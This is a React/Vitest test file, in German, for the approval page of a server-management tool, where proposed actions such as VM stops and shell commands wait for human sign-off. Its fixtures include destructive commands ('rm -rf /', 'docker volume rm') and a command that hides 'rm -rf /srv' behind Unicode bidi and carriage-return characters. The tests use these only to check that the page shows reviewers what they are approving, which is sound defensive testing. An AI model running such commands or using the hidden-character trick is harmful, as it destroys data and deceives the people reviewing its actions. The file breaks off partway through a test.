import { act, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { MemoryRouter, Route, RouterProvider, Routes, createMemoryRouter } from "react-router-dom";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import { GlobalDialogs } from "../components/GlobalDialogs";
import { ACTION_POLL_INTERVAL_MS, ACTION_REQUEST_TIMEOUT_MS, isOverdue } from "../lib/actions";
import { useWsSubscription } from "../lib/ws";
import { useAuthStore } from "../state/auth";
import { useDialogsStore } from "../state/dialogs";
import { DECK_EDITION, useEditionStore } from "../state/edition";
import { ActionsPage, expiryText, focusedActionId, RISK_LABEL } from "./ActionsPage";
import { RequireAuth } from "./RequireAuth";

vi.mock("../lib/ws", () => ({ useWsSubscription: vi.fn() }));

const HOSTS = [{ id: "h1", display_name: "Proxmox-Knoten pve2" }];

const PROPOSED_ACTION = {
  id: "a1", ext_id: "proxmox", action_type: "vm.stop", host_id: "h1",
  payload: {}, risk: "high", status: "proposed",
  proposed_by_type: "user", proposed_by_id: "u1", proposed_by_label: "nico", reason: "Testabschaltung",
  created_at: "2026-09-19T00:00:00Z",
};

function mockFetch(onCall?: (path: string, method: string) => void, actions: Record<string, unknown>[] = [PROPOSED_ACTION]) {
  return vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
    const url = typeof input === "string" ? input : input.toString();
    const method = init?.method ?? "GET";
    onCall?.(url, method);
    if (url.includes("/api/v1/hosts") && !url.includes("/actions")) {
      return new Response(JSON.stringify(HOSTS), { status: 200 });
    }
    if (url.includes("/api/v1/actions") && method === "GET") {
      return new Response(JSON.stringify(actions), { status: 200 });
    }
    if (url.endsWith("/api/v1/actions/a1/approve") && method === "POST") {
      return new Response(JSON.stringify({ ...PROPOSED_ACTION, status: "succeeded" }), { status: 200 });
    }
    if (url.endsWith("/api/v1/actions/a1/reject") && method === "POST") {
      return new Response(JSON.stringify({ ...PROPOSED_ACTION, status: "denied" }), { status: 200 });
    }
    if (url.endsWith("/api/v1/actions/a1/dismiss") && method === "POST") {
      return new Response(JSON.stringify({ ...PROPOSED_ACTION, status: "dismissed" }), { status: 200 });
    }
    throw new Error(`Unerwarteter Fetch in diesem Test: ${method} ${url}`);
  });
}

beforeEach(() => {
  useDialogsStore.setState({ confirmPending: null, promptPending: null });
  vi.mocked(useWsSubscription).mockClear();
});

afterEach(() => {
  vi.useRealTimers();
});

function loginAsAdmin() {
  useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
}

/** approve antwortet mit 202 'executing', GET /actions/a1 liefert der
 * Reihe nach `pollStatuses` (der letzte bleibt stehen). */
function mockBackgroundFetch(pollStatuses: Record<string, unknown>[], counters: { polls: number; lists: number }, base: Record<string, unknown> = PROPOSED_ACTION) {
  return vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
    const url = typeof input === "string" ? input : input.toString();
    const method = init?.method ?? "GET";
    if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
    if (url.endsWith("/api/v1/actions/a1") && method === "GET") {
      const body = pollStatuses[Math.min(counters.polls, pollStatuses.length - 1)];
      counters.polls += 1;
      return new Response(JSON.stringify({ ...base, ...body }), { status: 200 });
    }
    if (url.includes("/api/v1/actions") && method === "GET") {
      counters.lists += 1;
      return new Response(JSON.stringify([base]), { status: 200 });
    }
    if (url.endsWith("/api/v1/actions/a1/approve") && method === "POST") {
      return new Response(JSON.stringify({ ...base, status: "executing" }), { status: 202 });
    }
    throw new Error(`Unerwarteter Fetch: ${method} ${url}`);
  });
}

describe("ActionsPage", () => {
  it.each([
    ["Einzelfreigabe", "direkter Abfrage"],
    ["Einzelfreigabe", "hängendem Antwortkörper"],
    ["Einzelfreigabe", "Ereignis"],
    ["Einzelfreigabe", "erneutem Abo"],
    ["Einzelfreigabe", "laufender Aktion"],
    ["Einzelfreigabe", "früher Statusabfrage"],
    ["Einzelfreigabe", "zwischenzeitlichem Listenfehler"],
    ["Einzelfreigabe", "Ausführungsereignis nach der Freigabefrist"],
    ["Sammelfreigabe", "direkter Abfrage"],
    ["Sammelfreigabe", "hängendem Antwortkörper"],
    ["Sammelfreigabe", "Ereignis"],
    ["Sammelfreigabe", "erneutem Abo"],
    ["Sammelfreigabe", "vorübergehendem Ausfall"],
    ["Sammelfreigabe", "früher Statusabfrage"],
    ["Sammelfreigabe", "zwischenzeitlichem Listenfehler"],
    ["Sammelfreigabe", "Ausführungsereignis nach der Freigabefrist"],
  ])("gleicht eine verlorene Antwort zur %s bei %s ab", async (kind, trigger) => {
    const running = trigger === "laufender Aktion";
    const early = trigger === "früher Statusabfrage";
    const executed = trigger === "Ausführungsereignis nach der Freigabefrist";
    const listError = trigger === "zwischenzeitlichem Listenfehler";
    const hanging = trigger === "hängendem Antwortkörper";
    const retry = trigger === "vorübergehendem Ausfall" || listError;
    if (running || retry || early || executed || hanging) vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    const bulk = kind === "Sammelfreigabe";
    const first = { ...PROPOSED_ACTION, risk: "medium" };
    const rows = bulk ? [first, { ...first, id: "a2", reason: "Zweite Aktion" }] : [first];
    const approved = new Set<string>();
    const earlyReads = new Set<string>();
    let online = trigger === "direkter Abfrage" || running || early || executed || hanging;
    let finished = !running;
    let unavailableGets = 0;
    let hangingSignal: AbortSignal | null | undefined;
    const fetchActions = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const { pathname } = new URL(String(input), window.location.origin);
      if (pathname === "/api/v1/hosts") return Response.json(HOSTS);
      if (pathname === "/api/v1/actions") {
        if (listError && approved.size > 0 && !online) throw new TypeError("Liste nicht erreichbar");
        return Response.json(rows.filter((row) => !approved.has(row.id)));
      }
      const row = rows.find((a) => pathname === `/api/v1/actions/${a.id}` || pathname === `/api/v1/actions/${a.id}/approve`);
      if (!row) throw new Error(`Unerwarteter Fetch: ${input}`);
      if (init?.method === "POST") {
        if (!early && !executed) approved.add(row.id);
        if (hanging) {
          if (row.id !== first.id) return Response.json({ ...row, status: "executing" }, { status: 202 });
          hangingSignal = init.signal;
          return new Response(new ReadableStream<Uint8Array>({
            start(controller) {
              controller.enqueue(new TextEncoder().encode('{"status":'));
            },
          }));
        }
        throw new TypeError("Verbindung unterbrochen");
      }
      if (!online) {
        unavailableGets += 1;
        throw new TypeError("Verbindung unterbrochen");
      }
      if (!approved.has(row.id)) {
        earlyReads.add(row.id);
        return Response.json(row);
      }
      if (!finished) return Response.json({ ...row, status: "executing" });
      return Response.json({ ...row, status: "succeeded", result: { success: true, exit_code: 0 } });
    });
    vi.stubGlobal("fetch", fetchActions);
    render(<><ActionsPage /><GlobalDialogs /></>);

    await screen.findByText("Testabschaltung");
    if (bulk) {
      fireEvent.click(screen.getByLabelText("Alle auswählen"));
      fireEvent.click(screen.getByRole("button", { name: "Ausgewählte freigeben (2)" }));
      fireEvent.click(await screen.findByRole("button", { name: "Freigeben" }));
    } else {
      fireEvent.click(screen.getByRole("button", { name: "Bestätigen" }));
    }

    if (hanging) {
      await waitFor(() => expect(approved.size).toBe(1));
      await act(() => vi.advanceTimersByTimeAsync(ACTION_REQUEST_TIMEOUT_MS));
    }
    if (!early && !listError && !executed) await screen.findByText("Keine Aktionen in diesem Filter.");
    if (hanging) {
      await act(() => vi.advanceTimersByTimeAsync(ACTION_POLL_INTERVAL_MS));
    } else if (executed) {
      await waitFor(() => expect(earlyReads.size).toBe(rows.length));
      await act(() => vi.advanceTimersByTimeAsync(33_000));
      const callsBefore = fetchActions.mock.calls.length;
      await act(() => vi.advanceTimersByTimeAsync(3000));
      expect(fetchActions.mock.calls).toHaveLength(callsBefore);
      for (const row of rows) approved.add(row.id);
      const [, onEvent] = vi.mocked(useWsSubscription).mock.lastCall!;
      act(() => onEvent({ name: "action.executed", data: { action_id: first.id } }));
    } else if (early) {
      await waitFor(() => expect(earlyReads.size).toBe(rows.length));
      for (const row of rows) approved.add(row.id);
      await act(() => vi.advanceTimersByTimeAsync(3000));
    } else if (running) {
      expect(await screen.findByText(/vm\.stop: Läuft im Hintergrund/)).toBeInTheDocument();
      finished = true;
      await act(() => vi.advanceTimersByTimeAsync(3000));
    } else if (retry) {
      if (listError) {
        expect(await screen.findByTestId("load-error")).toHaveTextContent("Die Liste der Aktionen ließ sich gerade nicht laden");
        expect(screen.getAllByRole("button", { name: "Bestätigen" })).toHaveLength(rows.length);
      } else {
        await screen.findByText(/2 Freigaben unbestätigt/);
      }
      await waitFor(() => expect(unavailableGets).toBe(rows.length));
      online = true;
      await act(() => vi.advanceTimersByTimeAsync(3000));
    } else if (!online) {
      await waitFor(() => expect(unavailableGets).toBe(rows.length));
      online = true;
      const [, onEvent, onSubscribed] = vi.mocked(useWsSubscription).mock.lastCall!;
      act(() => {
        if (trigger === "Ereignis") onEvent({ name: "action.corrected", data: { action_id: first.id } });
        else onSubscribed?.();
      });
    }

    expect(await screen.findByText(bulk ? "2 gestartet. Ergebnis: 2 ausgeführt" : "vm.stop: Ausgeführt")).toBeInTheDocument();
    if (hanging) expect(hangingSignal?.aborted).toBe(true);
    if (listError) {
      expect(await screen.findByText("Keine Aktionen in diesem Filter.")).toBeInTheDocument();
      expect(screen.queryByTestId("load-error")).toBeNull();
      expect(screen.queryByRole("button", { name: "Bestätigen" })).toBeNull();
    }
    expect(fetchActions.mock.calls.filter(([, init]) => init?.method === "POST")).toHaveLength(rows.length);
  });

  it.each([
    ["Einzelfreigabe", "Ereignis"],
    ["Einzelfreigabe", "erneutem Abo"],
    ["Sammelfreigabe", "Ereignis"],
    ["Sammelfreigabe", "erneutem Abo"],
    ["verlorenen Einzelfreigabeantwort", "Ereignis"],
    ["verlorenen Sammelfreigabeantwort", "erneutem Abo"],
    ["verlorenen Einzelfreigabeantwort", "erneutem Abo vor Fristablauf"],
    ["verlorenen Sammelfreigabeantwort", "erneutem Abo vor Fristablauf"],
  ])("aktualisiert die %s nach der Wartefrist bei %s", async (kind, trigger) => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    const bulk = kind.includes("Sammelfreigabe");
    const lostReply = kind.startsWith("verlorenen");
    const resubscribeEarly = trigger === "erneutem Abo vor Fristablauf";
    const first = { ...PROPOSED_ACTION, risk: "medium" };
    const proposed = bulk ? [first, { ...first, id: "a2" }] : [first];
    const actions = new Map(proposed.map((action) => [action.id, action]));
    let offline = false;
    let failNextResult = false;
    const fetchActions = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const { pathname, searchParams } = new URL(String(input), window.location.origin);
      if (pathname === "/api/v1/hosts") return Response.json(HOSTS);
      if (pathname === "/api/v1/actions") {
        const filter = searchParams.get("status_");
        return Response.json([...actions.values()].filter((action) => !filter || action.status === filter));
      }
      const id = pathname.split("/")[4]!;
      const action = actions.get(id);
      if (!action) throw new Error(`Unerwarteter Fetch: ${input}`);
      if (pathname.endsWith("/approve") && init?.method === "POST") {
        const running = { ...action, status: "executing" };
        actions.set(id, running);
        if (id === "a2") {
          return Response.json({ detail: "Vorschlag ist nicht mehr im Zustand 'proposed' (jetzt: 'executing')." }, { status: 409 });
        }
        if (lostReply) throw new TypeError("Verbindung unterbrochen");
        return Response.json(running, { status: 202 });
      }
      if (pathname === `/api/v1/actions/${id}`) {
        if (id === "a1" && failNextResult) {
          failNextResult = false;
          return Response.json({}, { status: 503 });
        }
        return offline ? Response.json({}, { status: 503 }) : Response.json(action);
      }
      throw new Error(`Unerwarteter Fetch: ${input}`);
    });
    vi.stubGlobal("fetch", fetchActions);
    render(<><ActionsPage /><GlobalDialogs /></>);

    if (bulk) {
      fireEvent.click(await screen.findByLabelText("Alle auswählen"));
      fireEvent.click(screen.getByRole("button", { name: "Ausgewählte freigeben (2)" }));
      fireEvent.click(await screen.findByRole("button", { name: "Freigeben" }));
    } else {
      fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));
    }
    await screen.findByText(lostReply && bulk ? /^2 gestartet\. Läuft im Hintergrund/ : /Läuft im Hintergrund/);
    await screen.findByText("Keine Aktionen in diesem Filter.");
    offline = true;
    const subscription = vi.mocked(useWsSubscription).mock.calls.filter(([channel]) => channel === "events").at(-1)!;
    vi.setSystemTime(Date.now() + 60 * 60 * 1000 - (resubscribeEarly ? 1000 : 0));
    if (resubscribeEarly) act(() => subscription[2]?.());
    await act(() => vi.advanceTimersByTimeAsync(3000));
    const timeout = bulk ? /2 laufen noch, Läuft seit über einer Stunde/ : /Läuft seit über einer Stunde/;
    expect(await screen.findByText(timeout)).toBeInTheDocument();
    expect(screen.queryByText(/Läuft im Hintergrund/)).toBeNull();

    offline = false;
    failNextResult = true;
    actions.set("a1", { ...first, status: "succeeded" });
    if (bulk) actions.set("a2", { ...first, id: "a2", status: "succeeded" });
    act(() => {
      if (trigger.startsWith("erneutem Abo")) subscription[2]?.();
      else subscription[1]({ name: "action.corrected", data: { action_id: "a1" } });
    });

    const outcome = bulk ? "2 gestartet. Ergebnis: 2 ausgeführt" : "vm.stop: Ausgeführt";
    await waitFor(() => expect(failNextResult).toBe(false));
    expect(screen.getByText(/Läuft seit über einer Stunde/)).toBeInTheDocument();
    await act(() => vi.advanceTimersByTimeAsync(3000));
    expect(await screen.findByText(outcome)).toBeInTheDocument();
    expect(screen.queryByText(/Läuft seit über einer Stunde/)).toBeNull();
    expect(screen.getByText("Keine Aktionen in diesem Filter.")).toBeInTheDocument();
  });

  it.each([
    ["409", false],
    ["Verbindungsabbruch und Status expired", true],
  ])("zählt einen abgelaufenen Vorschlag als nicht mehr offen bei %s", async (_scenario, lostReply) => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    const expiresAt = Date.now() + 60_000;
    const proposal = { ...PROPOSED_ACTION, risk: "medium", expires_at: new Date(expiresAt).toISOString() };
    let expired = false;
    let detailReads = 0;
    const fallback = mockFetch();
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (url.endsWith("/a1/approve?wait=0")) {
        expired = true;
        vi.setSystemTime(expiresAt + 1);
        if (lostReply) throw new TypeError("Verbindung unterbrochen");
        return Response.json({ detail: "Vorschlag ist nicht mehr offen." }, { status: 409 });
      }
      if (url.endsWith("/actions/a1")) {
        detailReads += 1;
        return Response.json({ ...proposal, status: "expired" });
      }
      if (url.includes("/api/v1/actions")) return Response.json(expired ? [] : [proposal]);
      return fallback(input, init);
    }));
    render(<><ActionsPage /><GlobalDialogs /></>);

    fireEvent.click(await screen.findByLabelText("Alle auswählen"));
    fireEvent.click(screen.getByRole("button", { name: "Ausgewählte freigeben (1)" }));
    fireEvent.click(await screen.findByRole("button", { name: "Freigeben" }));
    expect(await screen.findByText("1 nicht mehr offen")).toBeInTheDocument();
    expect(screen.queryByText(/Freigaben unbestätigt/)).toBeNull();
    await act(() => vi.advanceTimersByTimeAsync(3000));
    expect(detailReads).toBe(lostReply ? 1 : 0);
  });

  it("wartet bei vorgestellter Browseruhr und noch offenem Serverstatus auf die Freigabe", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    const expiresAt = Date.now() + 60_000;
    const proposal = { ...PROPOSED_ACTION, risk: "medium", expires_at: new Date(expiresAt).toISOString() };
    const fallback = mockFetch();
    let detailReads = 0;
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (url.endsWith("/a1/approve?wait=0")) {
        vi.setSystemTime(expiresAt + 1);
        throw new TypeError("Verbindung unterbrochen");
      }
      if (url.endsWith("/actions/a1")) {
        detailReads += 1;
        return Response.json(detailReads === 1 ? proposal : { ...proposal, status: "succeeded", result: { success: true } });
      }
      if (url.includes("/api/v1/actions")) return Response.json([proposal]);
      return fallback(input, init);
    }));
    render(<><ActionsPage /><GlobalDialogs /></>);

    fireEvent.click(await screen.findByLabelText("Alle auswählen"));
    fireEvent.click(screen.getByRole("button", { name: "Ausgewählte freigeben (1)" }));
    fireEvent.click(await screen.findByRole("button", { name: "Freigeben" }));
    await waitFor(() => expect(detailReads).toBe(1));
    await act(() => vi.advanceTimersByTimeAsync(ACTION_POLL_INTERVAL_MS));
    expect(await screen.findByText("1 gestartet. Ergebnis: 1 ausgeführt")).toBeInTheDocument();
    expect(screen.queryByText("1 nicht mehr offen")).toBeNull();
  });

  it.each([
    ["Ereignis", "succeeded", "vm.stop: Ausgeführt"],
    ["erneutem Abo", "succeeded", "vm.stop: Ausgeführt"],
    ["Ereignis", "failed", "vm.stop: Fehlgeschlagen: Paketquelle nicht erreichbar"],
    ["Sammel-Freigabe", "succeeded", "1 gestartet"],
    ["langsamem Detailabruf", "succeeded", "vm.stop: Ausgeführt"],
  ])("aktualisiert bei %s die Rückmeldung zur Freigabe (%s)", async (trigger, status, outcome) => {
    if (trigger === "langsamem Detailabruf") vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    const proposed = { ...PROPOSED_ACTION, risk: "medium" };
    const failed = { ...proposed, status: "failed", result: { error: "Ausgang unbekannt" } };
    let action: typeof PROPOSED_ACTION & { result?: { error: string } } = proposed;
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const { pathname, searchParams } = new URL(String(input), window.location.origin);
      if (pathname === "/api/v1/hosts") return Response.json(HOSTS);
      if (pathname === "/api/v1/actions") {
        const filter = searchParams.get("status_");
        return Response.json(!filter || filter === action.status ? [action] : []);
      }
      if (pathname === "/api/v1/actions/a1/approve" && init?.method === "POST") {
        action = failed;
        return Response.json(action);
      }
      if (pathname === "/api/v1/actions/a1") {
        if (trigger === "langsamem Detailabruf") await new Promise((resolve) => setTimeout(resolve, 12_000));
        return Response.json(action);
      }
      throw new Error(`Unerwarteter Fetch: ${input}`);
    }));
    render(<><ActionsPage /><GlobalDialogs /></>);

    if (trigger === "Sammel-Freigabe") {
      fireEvent.click(await screen.findByLabelText("Alle auswählen"));
      fireEvent.click(screen.getByRole("button", { name: "Ausgewählte freigeben (1)" }));
      fireEvent.click(await screen.findByRole("button", { name: "Freigeben" }));
    } else {
      fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));
    }
    expect(await screen.findByText(/Ausgang unbekannt/)).toBeInTheDocument();
    expect(await screen.findByText("Keine Aktionen in diesem Filter.")).toBeInTheDocument();
    action = {
      ...failed, status, result: status === "failed" ? { error: "Paketquelle nicht erreichbar" } : undefined,
    };
    const subscription = vi.mocked(useWsSubscription).mock.calls.filter(([channel]) => channel === "events").at(-1)!;
    act(() => {
      if (trigger === "erneutem Abo") subscription[2]?.();
      else subscription[1]({ name: "action.corrected", data: { action_id: "a1" } });
    });

    if (trigger === "langsamem Detailabruf") await act(() => vi.advanceTimersByTimeAsync(12_000));
    expect(await screen.findByText(outcome)).toBeInTheDocument();
    expect(screen.queryByText(/Ausgang unbekannt/)).toBeNull();
    expect(screen.getByText("Keine Aktionen in diesem Filter.")).toBeInTheDocument();
  });

  it.each(["Ereignis", "erneutem Abo"])("zeigt nach %s den korrigierten Status", async (trigger) => {
    loginAsAdmin();
    const actions = [{ ...PROPOSED_ACTION, status: "failed", result: { error: "Ausgang unbekannt" } }];
    const fetchActions = mockFetch(undefined, actions);
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const { searchParams } = new URL(String(input), window.location.origin);
      const filter = searchParams.get("status_");
      return filter ? Response.json(actions.filter((action) => action.status === filter)) : fetchActions(input, init);
    }));
    render(<ActionsPage />);
    fireEvent.change(screen.getByRole("combobox", { name: /Status/ }), { target: { value: "" } });

    await screen.findByText("Ausgang unbekannt");
    actions[0] = { ...actions[0], status: "succeeded" };
    const subscription = vi.mocked(useWsSubscription).mock.calls.filter(([channel]) => channel === "events").at(-1)!;
    act(() => {
      if (trigger === "Ereignis") subscription[1]({ name: "action.corrected", data: { action_id: "a1" } });
      else subscription[2]?.();
    });

    const row = screen.getByText("Testabschaltung").closest("tr")!;
    expect(await within(row).findByText("Erfolgreich")).toBeInTheDocument();
    expect(within(row).queryByText("Ausgang unbekannt")).toBeNull();
  });

  it("zeigt wartende Aktionen mit aufgelöstem Host-Namen", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
    vi.stubGlobal("fetch", mockFetch());
    render(<ActionsPage />);

    await screen.findByText("Proxmox-Knoten pve2");
    expect(screen.getByText("proxmox/vm.stop")).toBeInTheDocument();
    expect(screen.getByText("Testabschaltung")).toBeInTheDocument();
  });

  it.each([true, false])("zeigt die vollständige Git-Quelle bei Freigaberecht %s", async (canApprove) => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: {
      id: "u3", username: "gast", display_name: null, email: null, is_owner: false, locale: "de",
      permissions: canApprove ? ["hosts.read", "actions.approve:high"] : ["hosts.read", "hosts.execute"],
    } });
    const source = { url: `https://git.example.org/team/${"a".repeat(150)}/shop`, ref: `release/${"b".repeat(150)}`, path: "shop/compose.yaml" };
    const apply = { ...PROPOSED_ACTION, action_type: "docker.stack_git_apply", ext_id: "docker", payload: { source } };
    vi.stubGlobal("fetch", mockFetch(undefined, [apply]));
    render(<ActionsPage />);

    const row = (await screen.findByText("Testabschaltung")).closest("tr")!;
    for (const value of Object.values(source)) {
      if (canApprove) expect(within(row).getByText(value)).toBeInTheDocument();
      else expect(within(row).queryByText(value)).toBeNull();
    }
    expect(within(row).queryByTestId("payload-a1")).toBeNull();
  });

  it("zeigt den Befehl einer Aktion, damit man weiß, was man bestätigt", async () => {
    loginAsAdmin();
    const withCommand = { ...PROPOSED_ACTION, action_type: "shell.exec", ext_id: "terminal", payload: { command: "apt-get upgrade -y\nreboot" }, gate_decision: { command_field: "command" } };
    vi.stubGlobal("fetch", mockFetch(undefined, [withCommand]));
    render(<ActionsPage />);

    const command = await screen.findByTestId("command-a1");
    expect(command.textContent).toBe("apt-get upgrade -y\nreboot");
    expect(screen.queryByText(/Befehl nur für Nutzer mit Server-Rechten sichtbar/)).toBeNull();
  });

  const HIDDEN_TARGET = {
    volume: "kundendaten", erfunden: "beliebig", optionen: { tiefe: [1, { ziel: "archiv" }] }, command: "docker volume rm test",
  };

  /** Feldname und Wert je Eintrag der Liste unter einer Aktion. */
  const listed = (id: string) => [...screen.getByTestId(`payload-${id}`).children].map((entry) =>
    [entry.querySelector("dt")!.textContent, entry.querySelector("dd")!.textContent]);

  it("zeigt bei einer Aktion ohne Befehl alle Angaben, auch ein Feld namens command", async () => {
    loginAsAdmin();
    vi.stubGlobal("fetch", mockFetch(undefined, [{ ...PROPOSED_ACTION, action_type: "docker.volume_remove", ext_id: "core", payload: HIDDEN_TARGET, gate_decision: { rule: "autonomy:propose" } }]));
    render(<ActionsPage />);

    await screen.findByText("Testabschaltung");
    expect(screen.queryByTestId("command-a1")).toBeNull();
    expect(listed("a1")).toEqual([
      ["volume", "kundendaten"], ["erfunden", "beliebig"], ["optionen", '{"tiefe":[1,{"ziel":"archiv"}]}'], ["command", "docker volume rm test"],
    ]);
  });

  it("zeigt neben dem Befehl die übrigen Angaben und den Befehl nur einmal", async () => {
    loginAsAdmin();
    vi.stubGlobal("fetch", mockFetch(undefined, [{ ...PROPOSED_ACTION, action_type: "shell.exec", ext_id: "terminal", payload: { command: "uptime -p", timeout: 30 }, gate_decision: { command_field: "command" } }]));
    render(<ActionsPage />);

    expect((await screen.findByTestId("command-a1")).textContent).toBe("uptime -p");
    expect(listed("a1")).toEqual([["timeout", "30"]]);
    expect(screen.getAllByText("uptime -p")).toHaveLength(1);
  });

  it.each([[["reboot"]], ["  "]])("behandelt ein Befehlsfeld mit dem Wert %j als gewöhnliche Angabe", async (command) => {
    loginAsAdmin();
    vi.stubGlobal("fetch", mockFetch(undefined, [{ ...PROPOSED_ACTION, payload: { command }, gate_decision: { command_field: "command" } }]));
    render(<ActionsPage />);

    expect(await screen.findByTestId("payload-a1")).toHaveTextContent("command");
    expect(screen.queryByTestId("command-a1")).toBeNull();
  });

  it("zeigt den Befehl einer schon beim Anlegen abgelehnten Aktion in der Liste", async () => {
    loginAsAdmin();
    vi.stubGlobal("fetch", mockFetch(undefined, [{ ...PROPOSED_ACTION, status: "denied", action_type: "shell.exec", payload: { command: "rm -rf /" }, gate_decision: { rule: "denylist" } }]));
    render(<ActionsPage />);

    await screen.findByText("Testabschaltung");
    expect(screen.queryByTestId("command-a1")).toBeNull();
    expect(listed("a1")).toEqual([["command", "rm -rf /"]]);
  });

  it("kürzt lange Angaben nicht und gibt ihnen einen eigenen Rollbereich", async () => {
    loginAsAdmin();
    const long = `${"x".repeat(5000)}ende`;
    vi.stubGlobal("fetch", mockFetch(undefined, [{ ...PROPOSED_ACTION, payload: { notiz: long, volume: "daten" } }]));
    render(<ActionsPage />);

    const value = await screen.findByText(long);
    expect(value).toHaveClass("max-h-40", "overflow-auto");
    expect(screen.getByText("daten")).toBeInTheDocument();
  });

  it("macht versteckte Zeichen in Feldname, Wert und Begründung sichtbar", async () => {
    loginAsAdmin();
    vi.stubGlobal("fetch", mockFetch(undefined, [{ ...PROPOSED_ACTION, reason: "Volume \u202Etset", payload: { "vol\u200Bume": "a\u202Eb", tief: { x: "c\u202Ed" } } }]));
    render(<ActionsPage />);

    expect(await screen.findByText("Volume ⟦U+202E⟧tset")).toHaveAttribute("data-label", "Begründung des Vorschlagenden");
    expect(screen.getByRole("columnheader", { name: "Begründung des Vorschlagenden" })).toBeInTheDocument();
    expect(listed("a1")).toEqual([["vol⟦U+200B⟧ume", "a⟦U+202E⟧b"], ["tief", '{"x":"c⟦U+202E⟧d"}']]);
  });

  it("kennzeichnet Zahlen, die der Browser nur gerundet kennt", async () => {
    loginAsAdmin();
    const huge = `1${"0".repeat(399)}`;
    const payload = `{"id":9007199254740993,"riesig":${huge},"minus":-${huge},"tief":{"x":[9007199254740993,1.5]},"zeit":30,"anteil":0.5}`;
    const body = JSON.stringify([{ ...PROPOSED_ACTION, payload: "PAYLOAD" }]).replace('"PAYLOAD"', payload);
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL) =>
      new Response(String(input).endsWith("/api/v1/hosts") ? JSON.stringify(HOSTS) : body, { status: 200 })));
    render(<ActionsPage />);

    await screen.findByText("Testabschaltung");
    const note = "(gerundet, genauer Wert nicht darstellbar)";
    expect(listed("a1")).toEqual([
      ["id", `9007199254740992 ${note}`], ["riesig", `∞ ${note}`], ["minus", `-∞ ${note}`],
      ["tief", `{"x":["9007199254740992 ${note}",1.5]}`], ["zeit", "30"], ["anteil", "0.5"],
    ]);
  });

  it("zeigt ohne Einblick in die Angaben nur den Hinweis", async () => {
    loginAsAdmin();
    vi.stubGlobal("fetch", mockFetch(undefined, [{ ...PROPOSED_ACTION, payload: { container: "web" }, payload_hidden: true }]));
    render(<ActionsPage />);

    expect(await screen.findByText("Befehl nur für Nutzer mit Server-Rechten sichtbar")).toBeInTheDocument();
    expect(screen.queryByTestId("payload-a1")).toBeNull();
  });

  it.each([
    ["im eigenen Block", {}, ["project"]],
    ["nach der Entscheidung in der Liste", { status: "succeeded" }, ["project", "source"]],
    ["unlesbar in der Liste", { payload: { project: "shop", source: "kaputt" } }, ["project", "source"]],
    ["bei anderer Aktionsart in der Liste", { action_type: "docker.stack_down" }, ["project", "source"]],
  ])("zeigt die Git-Quelle %s", async (_name, change, fields) => {
    loginAsAdmin();
    const source = { url: "https://git.example.org/shop", ref: "main", path: "compose.yaml" };
    vi.stubGlobal("fetch", mockFetch(undefined, [{ ...PROPOSED_ACTION, action_type: "docker.stack_git_apply", payload: { project: "shop", source }, ...change }]));
    render(<ActionsPage />);

    await screen.findByText("Testabschaltung");
    expect(listed("a1").map(([name]) => name)).toEqual(fields);
  });

  it("zeigt versteckte Zeichen im Befehl als sichtbare Marken", async () => {
    loginAsAdmin();
    const tricky = "echo harmlos \u202Etxt.sh\u200B\rrm -rf /srv";
    const withCommand = { ...PROPOSED_ACTION, action_type: "shell.exec", ext_id: "terminal", payload: { command: tricky }, gate_decision: { command_field: "command" } };
    vi.stubGlobal("fetch", mockFetch(undefined, [withCommand]));
    render(<ActionsPage />);

    const command = await screen.findByTestId("command-a1");
    expect(command.textContent).toBe("echo harmlos ⟦U+202E⟧txt.sh⟦U+200B⟧⟦U+000D⟧rm -rf /srv");
    expect(command.textContent).not.toContain("\u202E");
    expect(command.textContent).not.toContain("\r");
  });

  it("lädt bei einer Compose-Änderung den Unterschied erst auf Klick", async () => {
    loginAsAdmin();
    const save = { ...PROPOSED_ACTION, action_type: "docker.stack_save", ext_id: "docker", payload: { host_id: "h1", project: "shop" } };
    const calls: string[] = [];
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL) => {
      const url = typeof input === "string" ? input : input.toString();
      calls.push(url);
      if (url.includes("save-proposals/a1")) return new Response(JSON.stringify({ content: "services: {}", diff: "+  neu: 1" }), { status: 200 });
      if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
      return new Response(JSON.stringify([save]), { status: 200 });
    }));
    render(<ActionsPage />);

    fireEvent.click(await screen.findByRole("button", { name: "Änderung ansehen" }));
    expect((await screen.findByTestId("proposal-a1")).textContent).toContain("+  neu: 1");
    expect(calls.some((c) => c.endsWith("/api/v1/ext/docker/hosts/h1/stacks/shop/save-proposals/a1"))).toBe(true);
  });

  it("zeigt die Compose-Änderung nicht, wenn man weder freigeben darf noch selbst vorgeschlagen hat", async () => {
